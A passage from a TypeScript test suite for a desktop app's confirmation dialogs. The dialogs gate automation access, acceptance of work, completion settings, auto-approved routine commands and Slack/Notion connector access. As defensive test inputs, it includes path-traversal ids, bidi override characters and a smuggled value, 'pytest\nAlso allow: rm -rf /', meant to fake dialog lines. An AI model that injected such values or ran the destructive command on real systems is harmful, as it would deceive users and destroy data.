		const result = await changeAccess({ automationId: "auto-1", access: "worker", allowances: [{ kind: "tool", value: "x" }] });

		expect(result).toEqual({ status: "changed", view: automationView({ access: "worker" }) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				message: "Let the automation Morning report run with worker access?",
				buttons: ["Cancel", "Allow worker access"],
			}),
		);
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail).toBe(
			[
				"LADO mode sessions this automation starts from now on run with worker access. Sessions already running keep their access.",
				"Project ID: demo",
				"Automation ID: auto-1",
				"",
				trayCatalogs.en["lado.presence.automationAccess.warning"],
			].join("\n"),
		);
		// The warning says what the hook does not block.
		expect(detail).toContain("It does not block writes to a production database or changes to files outside the repository.");
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${accessPath}`],
			["PUT", `${BASE}${accessPath}`],
		]);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ access: "worker" }));
	});

	it("sends nothing when the human cancels or the access is already worker", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeAccess({ automationId: "auto-1", access: "worker" })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const current = automationView({ access: "worker" });
		const already = setup({}, { automationAccess: () => json(200, current) });
		await expect(already.changeAccess({ automationId: "auto-1", access: "worker" })).resolves.toEqual({ status: "changed", view: current });
		expect(already.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(already.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender, another access and a bad id, before reading anything", async () => {
		for (const [input, sender, code] of [
			[{ automationId: "auto-1", access: "worker" }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ automationId: "auto-1", access: "writes" }, undefined, "LADO_AUTOMATION_ACCESS_INVALID"],
			[{ automationId: "auto-1", access: "read_only" }, undefined, "LADO_AUTOMATION_ACCESS_INVALID"],
			[{ automationId: "auto-1" }, undefined, "LADO_AUTOMATION_ACCESS_INVALID"],
			[{ automationId: "../auto-1", access: "worker" }, undefined, "LADO_AUTOMATION_ID_INVALID"],
		] as const) {
			const { changeAccess, fetch, dialog } = setup();
			await expect(changeAccess(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch, code).not.toHaveBeenCalled();
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's view cannot be read, and returns its refusals", async () => {
		const unreadable = setup({}, { automationAccess: () => json(200, { ...automationView(), access: "admin" }) });
		await expect(unreadable.changeAccess({ automationId: "auto-1", access: "worker" })).resolves.toMatchObject({
			code: "LADO_PRESENCE_ANSWER_UNREADABLE",
		});
		expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();

		const refusal = { error: "forbidden", code: "LADO_PRESENCE_REPLAYED", message: "The presence proof was already used." };
		const refused = setup({}, { automationAccessPut: () => json(403, refusal) });
		await expect(refused.changeAccess({ automationId: "auto-1", access: "worker" })).resolves.toEqual({
			status: "error",
			code: refusal.code,
			message: refusal.message,
		});
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR", "ru", "tr"] as const) {
			const { changeAccess, dialog } = setup({ locale: () => locale });
			await changeAccess({ automationId: "auto-1", access: "worker" });
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.automationAccess.title"].replace("{{name}}", "Morning report"),
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.automationAccess.confirm"]],
			});
			expect(dialogOptions(dialog).detail, locale).toContain(catalog["lado.presence.automationAccess.warning"]);
		}
	});
});

// LADO fork: accepting a session's work without a passed completion check (#122).
describe("accepting a session's work without a passed completion check", () => {
	const checksPath = "/api/v1/lado/tasks/lado-task-1/completion-checks";
	const acceptPath = "/api/v1/lado/completion-checks/lado-completion-1/accept";
	const request = { taskId: "lado-task-1", checkId: "lado-completion-1" };

	it("reads the check from the task's checks, names what is missing, then signs the accept route", async () => {
		const { acceptCompletion, calls, dialog, window } = setup();
		// The renderer cannot add anything to the request.
		const result = await acceptCompletion({ ...request, state: "complete", headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "accepted", check: completionCheckView({ state: "accepted" }) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Accept this work without passing the completion check?",
				buttons: ["Cancel", "Accept"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task ID: lado-task-1",
				"",
				"The judge found conditions missing:",
				"S3: The settings card was not added.",
				"T2: The done note shows no vitest run.",
				"",
				trayCatalogs.en["lado.presence.completionAccept.warning"],
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${checksPath}`],
			["POST", `${BASE}${acceptPath}`],
		]);
		expectSigned(calls[1]!, "POST", "{}");
	});

	it("names the part and why LADO stopped for an escalated check, and counts the missing it does not show", async () => {
		const missing = Array.from({ length: 12 }, (_, i) => ({ id: `S${i + 1}`, reason: `step ${i + 1}\u202e missing` }));
		const escalated = completionCheckView({ state: "escalated", escalation: "same_reason", role: "part", partId: "front", missing });
		const { acceptCompletion, dialog } = setup({}, {
			completionChecks: () => json(200, { checks: [escalated] }),
			completionAccept: () => json(200, { ...escalated, state: "accepted" }),
		});
		await expect(acceptCompletion(request)).resolves.toMatchObject({ status: "accepted", check: { state: "accepted", partId: "front" } });
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail.startsWith("Task ID: lado-task-1\nPart: front\n\nLADO stopped for you: the same conditions were missing several times in a row.\n\n")).toBe(true);
		expect(detail).toContain("S10: step 10 missing");
		expect(detail).not.toContain("S11:");
		expect(detail).toContain("…and 2 more");
		// The judge's text cannot reorder the dialog.
		expect(detail).not.toContain("\u202e");

		const judgeFailed = completionCheckView({ state: "escalated", escalation: "judge_failed", missing: [] });
		const failed = setup({}, { completionChecks: () => json(200, { checks: [judgeFailed] }) });
		await failed.acceptCompletion(request);
		const failedDetail = dialogOptions(failed.dialog).detail ?? "";
		expect(failedDetail).toContain("LADO stopped for you: the judge could not finish.");
		expect(failedDetail).not.toContain("The judge found conditions missing:");
	});

	it("sends nothing when the human cancels", async () => {
		const { acceptCompletion, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(acceptCompletion(request)).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender and bad ids before reading anything", async () => {
		for (const [input, sender, code] of [
			[request, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ checkId: "lado-completion-1" }, undefined, "LADO_TASK_ID_INVALID"],
			[{ taskId: "../lado-task-1", checkId: "lado-completion-1" }, undefined, "LADO_TASK_ID_INVALID"],
			[{ taskId: "lado-task-1" }, undefined, "LADO_COMPLETION_CHECK_ID_INVALID"],
			[{ taskId: "lado-task-1", checkId: "lado-completion-1/accept" }, undefined, "LADO_COMPLETION_CHECK_ID_INVALID"],
			[{ taskId: "lado-task-1", checkId: ".hidden" }, undefined, "LADO_COMPLETION_CHECK_ID_INVALID"],
		] as const) {
			const { acceptCompletion, fetch, dialog } = setup();
			await expect(acceptCompletion(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch, code).not.toHaveBeenCalled();
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
		}
	});

	it("does not ask about a check the daemon would refuse or cannot be read", async () => {
		for (const [checks, code] of [
			[[completionCheckView({ id: "lado-completion-2" })], "LADO_COMPLETION_CHECK_NOT_FOUND"],
			[[completionCheckView({ mode: "observe" })], "LADO_COMPLETION_ACCEPT_REFUSED"],
			[[completionCheckView({ state: "complete", missing: [] })], "LADO_COMPLETION_ACCEPT_REFUSED"],
			[[completionCheckView({ state: "judging", missing: [] })], "LADO_COMPLETION_ACCEPT_REFUSED"],
			[[completionCheckView({ state: "accepted" })], "LADO_COMPLETION_ACCEPT_REFUSED"],
			[[completionCheckView({ taskId: "lado-task-2" })], "LADO_PRESENCE_ANSWER_UNREADABLE"],
			[[completionCheckView({ missing: [{ id: "S1" }] as unknown as LadoPresenceCompletionCheck["missing"] })], "LADO_PRESENCE_ANSWER_UNREADABLE"],
			[[completionCheckView({ escalation: "tired" as LadoPresenceCompletionCheck["escalation"] })], "LADO_PRESENCE_ANSWER_UNREADABLE"],
			[undefined, "LADO_PRESENCE_ANSWER_UNREADABLE"],
		] as const) {
			const { acceptCompletion, calls, dialog } = setup({}, { completionChecks: () => json(200, { checks }) });
			await expect(acceptCompletion(request), code).resolves.toMatchObject({ status: "error", code });
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), code).toEqual(["GET"]);
		}
	});

	it("returns the daemon's refusal and an unreadable answer", async () => {
		const refusal = { error: "forbidden", code: "LADO_COMPLETION_ACCEPT_REFUSED", message: "The check is no longer escalated." };
		const refused = setup({}, { completionAccept: () => json(409, refusal) });
		await expect(refused.acceptCompletion(request)).resolves.toEqual({ status: "error", code: refusal.code, message: refusal.message });

		const unreadable = setup({}, { completionAccept: () => json(200, { id: "lado-completion-9" }) });
		await expect(unreadable.acceptCompletion(request)).resolves.toMatchObject({ code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of APP_LOCALES) {
			const { acceptCompletion, dialog } = setup({ locale: () => locale });
			await acceptCompletion(request);
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.completionAccept.title"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.completionAccept.confirm"]],
			});
			expect(dialogOptions(dialog).detail, locale).toContain(catalog["lado.presence.completionAccept.warning"]);
			if (locale !== "en") expect(catalog["lado.presence.completionAccept.title"], locale).not.toBe(trayCatalogs.en["lado.presence.completionAccept.title"]);
		}
	});
});

// LADO fork: changing the completion settings (#122).
describe("changing the completion settings", () => {
	const settingsPath = "/api/v1/lado/completion-settings";

	it("names each change and what enforce does to running work, then signs exactly the three settings", async () => {
		const { changeCompletionSettings, calls, dialog, window } = setup();
		// The renderer cannot set modeSince or add fields.
		const result = await changeCompletionSettings({ mode: "enforce", parts: true, maxChecks: 7, modeSince: "2020-01-01T00:00:00Z", extra: 1 });

		expect(result).toEqual({
			status: "changed",
			settings: { mode: "enforce", parts: true, maxChecks: 7, modeSince: "2026-12-16T00:00:00Z" },
		});
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ type: "question", message: "Change the completion check settings?", buttons: ["Cancel", "Change"] }),
		);
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[
				["Mode: Observe → Enforce", en["lado.presence.completionSettings.partsOn"], "Checks before LADO stops for you: 5 → 7"].join("\n"),
				en["lado.presence.completionSettings.enforceNote"],
				en["lado.presence.completionSettings.detail"],
			].join("\n\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ mode: "enforce", parts: true, maxChecks: 7 }));
	});

	it("needs the human for every change, also one that only tightens or only lowers", async () => {
		const en = trayCatalogs.en;
		for (const [current, next, lines] of [
			[{ mode: "enforce" }, { mode: "observe", parts: false, maxChecks: 5 }, ["Mode: Enforce → Observe", en["lado.presence.completionSettings.releaseNote"]]],
			[{ mode: "enforce" }, { mode: "off", parts: false, maxChecks: 5 }, ["Mode: Enforce → Off", en["lado.presence.completionSettings.releaseNote"], en["lado.presence.completionSettings.offNote"]]],
			[{ mode: "off" }, { mode: "observe", parts: false, maxChecks: 5 }, ["Mode: Off → Observe", en["lado.presence.completionSettings.observeNote"]]],
			[{ parts: true }, { mode: "observe", parts: false, maxChecks: 5 }, [en["lado.presence.completionSettings.partsOff"]]],
			[{ maxChecks: 5 }, { mode: "observe", parts: false, maxChecks: 1 }, ["Checks before LADO stops for you: 5 → 1"]],
		] as const) {
			const { changeCompletionSettings, calls, dialog } = setup({}, { completionSettings: () => json(200, completionSettingsView(current)) });
			await expect(changeCompletionSettings(next), JSON.stringify(next)).resolves.toMatchObject({ status: "changed", settings: next });
			expect(dialogOptions(dialog).detail, JSON.stringify(next)).toBe([...lines, en["lado.presence.completionSettings.detail"]].join("\n\n"));
			expectSigned(calls[1]!, "PUT", JSON.stringify(next));
		}
	});

	it("sends nothing when nothing changes or the human cancels", async () => {
		const same = setup();
		await expect(same.changeCompletionSettings({ mode: "observe", parts: false, maxChecks: 5 })).resolves.toEqual({
			status: "changed",
			settings: completionSettingsView(),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeCompletionSettings({ mode: "enforce", parts: false, maxChecks: 5 })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender and invalid settings before reading anything", async () => {
		for (const [input, sender, code] of [
			[{ mode: "enforce", parts: false, maxChecks: 5 }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ mode: "strict", parts: false, maxChecks: 5 }, undefined, "LADO_COMPLETION_SETTINGS_INVALID"],
			[{ mode: "enforce", parts: "yes", maxChecks: 5 }, undefined, "LADO_COMPLETION_SETTINGS_INVALID"],
			[{ mode: "enforce", parts: false, maxChecks: 0 }, undefined, "LADO_COMPLETION_SETTINGS_INVALID"],
			[{ mode: "enforce", parts: false, maxChecks: 11 }, undefined, "LADO_COMPLETION_SETTINGS_INVALID"],
			[{ mode: "enforce", parts: false, maxChecks: 2.5 }, undefined, "LADO_COMPLETION_SETTINGS_INVALID"],
			[{ mode: "enforce", parts: false }, undefined, "LADO_COMPLETION_SETTINGS_INVALID"],
		] as const) {
			const { changeCompletionSettings, fetch, dialog } = setup();
			await expect(changeCompletionSettings(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch, code).not.toHaveBeenCalled();
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's settings cannot be read, and returns its refusals", async () => {
		const unreadable = setup({}, { completionSettings: () => json(200, { ...completionSettingsView(), mode: "strict" }) });
		await expect(unreadable.changeCompletionSettings({ mode: "enforce", parts: false, maxChecks: 5 })).resolves.toMatchObject({
			code: "LADO_PRESENCE_ANSWER_UNREADABLE",
		});
		expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();

		const refusal = { error: "forbidden", code: "LADO_PRESENCE_REPLAYED", message: "The presence proof was already used." };
		const refused = setup({}, { completionSettingsPut: () => json(403, refusal) });
		await expect(refused.changeCompletionSettings({ mode: "enforce", parts: false, maxChecks: 5 })).resolves.toEqual({
			status: "error",
			code: refusal.code,
			message: refusal.message,
		});
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of APP_LOCALES) {
			const { changeCompletionSettings, dialog } = setup({ locale: () => locale });
			await changeCompletionSettings({ mode: "enforce", parts: false, maxChecks: 5 });
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.completionSettings.title"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.completionSettings.confirm"]],
			});
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toContain(
				catalog["lado.presence.completionSettings.mode"]
					.replace("{{from}}", catalog["lado.presence.completionSettings.modeObserve"])
					.replace("{{to}}", catalog["lado.presence.completionSettings.modeEnforce"]),
			);
			expect(detail, locale).toContain(catalog["lado.presence.completionSettings.enforceNote"]);
		}
	});
});

// LADO fork: letting a project's run workers run more routine commands
// without asking (#196).
describe("changing the automatic approval settings", () => {
	const routinePath = "/api/v1/lado/projects/demo/routine";

	it("names each added command with a warning, then signs exactly the settings against the hash it read", async () => {
		const { changeRoutineSettings, calls, dialog, window } = setup();
		// The renderer cannot name the hash or add fields; commands are trimmed.
		const result = await changeRoutineSettings({
			projectId: "demo",
			disabled: false,
			extraCommands: ["./gradlew test", "  ruff check  "],
			sha256: "f".repeat(64),
			extra: 1,
		});

		expect(result).toEqual({
			status: "changed",
			settings: routineSettingsView({ extraCommands: ["./gradlew test", "ruff check"], sha256: "b".repeat(64) }),
		});
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Let this project's LADO workers run more commands without asking?",
				buttons: ["Cancel", "Change"],
			}),
		);
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Also allow: ruff check",
				en["lado.presence.routineSettings.detail"].replace("{{project}}", "demo"),
				en["lado.presence.routineSettings.warning"],
			].join("\n\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${routinePath}`],
			["PUT", `${BASE}${routinePath}`],
		]);
		expectSigned(
			calls[1]!,
			"PUT",
			JSON.stringify({ disabled: false, extraCommands: ["./gradlew test", "ruff check"], baseSha256: "a".repeat(64) }),
		);
	});

	it("names the commands that apply again when it turns automatic approval on", async () => {
		const { changeRoutineSettings, calls, dialog } = setup({}, { routineSettings: () => json(200, routineSettingsView({ disabled: true })) });
		await expect(changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["./gradlew test"] })).resolves.toMatchObject({
			status: "changed",
			settings: { disabled: false, extraCommands: ["./gradlew test"] },
		});
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[
				[en["lado.presence.routineSettings.turnOn"], "Allowed again: ./gradlew test"].join("\n"),
				en["lado.presence.routineSettings.detail"].replace("{{project}}", "demo"),
				en["lado.presence.routineSettings.warning"],
			].join("\n\n"),
		);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ disabled: false, extraCommands: ["./gradlew test"], baseSha256: "a".repeat(64) }));
	});

	it("refuses a change that lets the workers run nothing more, without asking or sending it", async () => {
		const off = () => json(200, routineSettingsView({ disabled: true }));
		for (const [name, change, route] of [
			["turning it off", { disabled: true, extraCommands: ["./gradlew test"] }, undefined],
			["removing a command", { disabled: false, extraCommands: [] }, undefined],
			["turning it off while adding", { disabled: true, extraCommands: ["./gradlew test", "pytest"] }, undefined],
			["adding while it is off", { disabled: true, extraCommands: ["./gradlew test", "pytest"] }, off],
		] as const) {
			const { changeRoutineSettings, calls, dialog } = setup({}, route ? { routineSettings: route } : {});
			await expect(changeRoutineSettings({ projectId: "demo", ...change }), name).resolves.toEqual({
				status: "error",
				code: "LADO_ROUTINE_SETTINGS_INVALID",
				message: "Only a change that lets the workers run more needs the desktop app.",
			});
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET"]);
		}
	});

	it("names both what a change adds and what it removes", async () => {
		const { changeRoutineSettings, calls, dialog } = setup();
		await expect(changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["ruff check"] })).resolves.toMatchObject({ status: "changed" });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[
				["Also allow: ruff check", "No longer allow: ./gradlew test"].join("\n"),
				en["lado.presence.routineSettings.detail"].replace("{{project}}", "demo"),
				en["lado.presence.routineSettings.warning"],
			].join("\n\n"),
		);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ disabled: false, extraCommands: ["ruff check"], baseSha256: "a".repeat(64) }));
	});

	it("shows a command as one line, so it cannot fake the dialog's other lines", async () => {
		const { changeRoutineSettings, dialog, fetch } = setup();
		await expect(
			changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["./gradlew test", "pytest\nAlso allow: rm -rf /"] }),
		).resolves.toMatchObject({ status: "error", code: "LADO_ROUTINE_SETTINGS_INVALID", details: { problems: [{ index: 1, reason: "control_character" }] } });
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("sends nothing when nothing changes or the human cancels", async () => {
		const same = setup();
		await expect(same.changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["./gradlew test"] })).resolves.toEqual({
			status: "changed",
			settings: routineSettingsView(),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["pytest"] })).resolves.toEqual({
			status: "cancelled",
		});
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender, a bad project and invalid settings before reading anything", async () => {
		const many = Array.from({ length: 21 }, (_, index) => `cmd${index}`);
		for (const [input, sender, code] of [
			[{ projectId: "demo", disabled: false, extraCommands: [] }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ projectId: "../demo", disabled: false, extraCommands: [] }, undefined, "LADO_PROJECT_ID_INVALID"],
			[{ projectId: "", disabled: false, extraCommands: [] }, undefined, "LADO_PROJECT_ID_INVALID"],
			[{ projectId: "demo", disabled: "no", extraCommands: [] }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
			[{ projectId: "demo", disabled: false }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
			[{ projectId: "demo", disabled: false, extraCommands: many }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
			[{ projectId: "demo", disabled: false, extraCommands: [" "] }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
			[{ projectId: "demo", disabled: false, extraCommands: [1] }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
			[{ projectId: "demo", disabled: false, extraCommands: ["x".repeat(513)] }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
			[{ projectId: "demo", disabled: false, extraCommands: ["pytest", " pytest"] }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
			[{ projectId: "demo", disabled: false, extraCommands: ["pytest\u202e"] }, undefined, "LADO_ROUTINE_SETTINGS_INVALID"],
		] as const) {
			const { changeRoutineSettings, fetch, dialog } = setup();
			await expect(changeRoutineSettings(input, sender ?? undefined), JSON.stringify(input)).resolves.toMatchObject({ status: "error", code });
			expect(fetch, code).not.toHaveBeenCalled();
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's settings cannot be read, and returns its refusals", async () => {
		for (const body of [
			{ ...routineSettingsView(), projectId: "other" },
			{ ...routineSettingsView(), sha256: "nope" },
			{ ...routineSettingsView(), extraCommands: [1] },
			{ ...routineSettingsView(), disabled: "no" },
		]) {
			const unreadable = setup({}, { routineSettings: () => json(200, body) });
			await expect(unreadable.changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["pytest"] })).resolves.toMatchObject({
				code: "LADO_PRESENCE_ANSWER_UNREADABLE",
			});
			expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
		}

		const changedMeanwhile = { error: "conflict", code: "LADO_ROUTINE_SETTINGS_CHANGED", message: "The settings changed." };
		const refused = setup({}, { routineSettingsPut: () => json(409, changedMeanwhile) });
		await expect(refused.changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["pytest"] })).resolves.toEqual({
			status: "error",
			code: changedMeanwhile.code,
			message: changedMeanwhile.message,
		});
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of APP_LOCALES) {
			const { changeRoutineSettings, dialog } = setup(
				{ locale: () => locale },
				{ routineSettings: () => json(200, routineSettingsView({ disabled: true })) },
			);
			await changeRoutineSettings({ projectId: "demo", disabled: false, extraCommands: ["./gradlew test", "pytest"] });
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.routineSettings.title"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.change"]],
			});
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toContain(catalog["lado.presence.routineSettings.turnOn"]);
			expect(detail, locale).toContain(catalog["lado.presence.routineSettings.added"].replace("{{command}}", "pytest"));
			expect(detail, locale).toContain(catalog["lado.presence.routineSettings.kept"].replace("{{command}}", "./gradlew test"));
			expect(detail, locale).toContain(catalog["lado.presence.routineSettings.warning"]);
			if (locale !== "en") expect(catalog["lado.presence.routineSettings.title"], locale).not.toBe(trayCatalogs.en["lado.presence.routineSettings.title"]);
		}
	});
});

// A catalog line with its placeholders filled, as main's translator fills them.
function filled(catalog: Record<string, string>, key: string, vars: Record<string, string | number> = {}): string {
	let text = catalog[key] ?? "";
	for (const [name, value] of Object.entries(vars)) text = text.split(`{{${name}}}`).join(String(value));
	return text;
}

// LADO fork: which sessions get a connector and a Slack connector's allowed
// channels per project (#253).
describe("changing a connector's access", () => {
	const accessPath = "/api/v1/lado/connectors/conn-1/access";
	const en = trayCatalogs.en as Record<string, string>;

	it("names the receivers and each channel change with the workspace, then signs exactly the access against the hash it read", async () => {
		const { changeConnectorAccess, calls, dialog, window } = setup();
		// The renderer cannot name the hash or add fields; IDs are trimmed and
		// a name loses its leading #.
		const result = await changeConnectorAccess({
			connectorId: "conn-1",
			receivers: "all",
			channels: { demo: [{ id: "G0456DEF" }, { id: " C0123ABC ", name: "#partner-team", extra: 1 }] },
			baseSha256: "f".repeat(64),
			sneaky: true,
		});

		const sentChannels = { demo: [{ id: "C0123ABC", name: "partner-team" }, { id: "G0456DEF" }] };
		expect(result).toEqual({
			status: "changed",
			access: connectorAccessView({ receivers: "all", channels: sentChannels, sha256: "b".repeat(64) }),
		});
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Change which sessions can use this connector?",
				buttons: ["Cancel", "Change"],
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				[
					en["lado.presence.connectorAccess.receiversAll"],
					"Rename in demo: #partner-team (C0123ABC)",
					"Allow in demo: G0456DEF",
					"No longer allow in demo: #old (C0999XYZ)",
				].join("\n"),
				["Connector: Slack", "Signed in to Acme (T0001) as dev (U0001)."].join("\n"),
				en["lado.presence.connectorAccess.warningSlack"],
			].join("\n\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${accessPath}`],
			["PUT", `${BASE}${accessPath}`],
		]);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ receivers: "all", channels: sentChannels, baseSha256: "a".repeat(64) }));
	});

	it("confirms narrowing the same way, and names a connector that is not Slack without channels or a workspace", async () => {
		const notion = connectorAccessView({ name: "Notion", slack: false, receivers: "all", channels: {} });
		delete (notion as Partial<LadoPresenceConnectorAccess>).identity;
		const { changeConnectorAccess, calls, dialog } = setup({}, { connectorAccess: () => json(200, notion) });
		await expect(changeConnectorAccess({ connectorId: "conn-1", receivers: "orchestrator", channels: {} })).resolves.toMatchObject({
			status: "changed",
			access: { receivers: "orchestrator" },
		});
		expect(dialogOptions(dialog).detail).toBe(
			[en["lado.presence.connectorAccess.receiversOrchestrator"], "Connector: Notion", en["lado.presence.connectorAccess.warning"]].join("\n\n"),
		);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ receivers: "orchestrator", channels: {}, baseSha256: "a".repeat(64) }));

		// Channels belong to a Slack connector only.
		const refused = setup({}, { connectorAccess: () => json(200, notion) });
		await expect(
			refused.changeConnectorAccess({ connectorId: "conn-1", receivers: "all", channels: { demo: [{ id: "C0123ABC" }] } }),
		).resolves.toMatchObject({ status: "error", code: "INVALID_CONNECTOR_CHANNELS" });
		expect(refused.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(refused.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("says when the Slack workspace and user are not confirmed, and counts the changes it does not list", async () => {
		const unconfirmed = connectorAccessView({ channels: {} });
		delete (unconfirmed as Partial<LadoPresenceConnectorAccess>).identity;
		const many = Array.from({ length: 35 }, (_, index) => ({ id: `C${String(index).padStart(4, "0")}` }));
		const { changeConnectorAccess, dialog } = setup({}, { connectorAccess: () => json(200, unconfirmed) });
		await changeConnectorAccess({ connectorId: "conn-1", receivers: "orchestrator", channels: { demo: many } });
		const [changes, about] = (dialogOptions(dialog).detail ?? "").split("\n\n");
		const lines = changes!.split("\n");
		expect(lines).toHaveLength(31);
		expect(lines[0]).toBe("Allow in demo: C0000");
		expect(lines[30]).toBe("…and 5 more channel changes.");
		expect(about).toBe(["Connector: Slack", en["lado.presence.connectorAccess.noIdentity"]].join("\n"));
	});

	it("sends nothing when nothing changes or the human cancels", async () => {
		const same = setup();
		await expect(
			same.changeConnectorAccess({
				connectorId: "conn-1",
				receivers: "orchestrator",
				channels: { demo: [{ id: "C0999XYZ", name: "old" }, { id: "C0123ABC", name: "partner" }] },
			}),
		).resolves.toEqual({ status: "changed", access: connectorAccessView() });
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
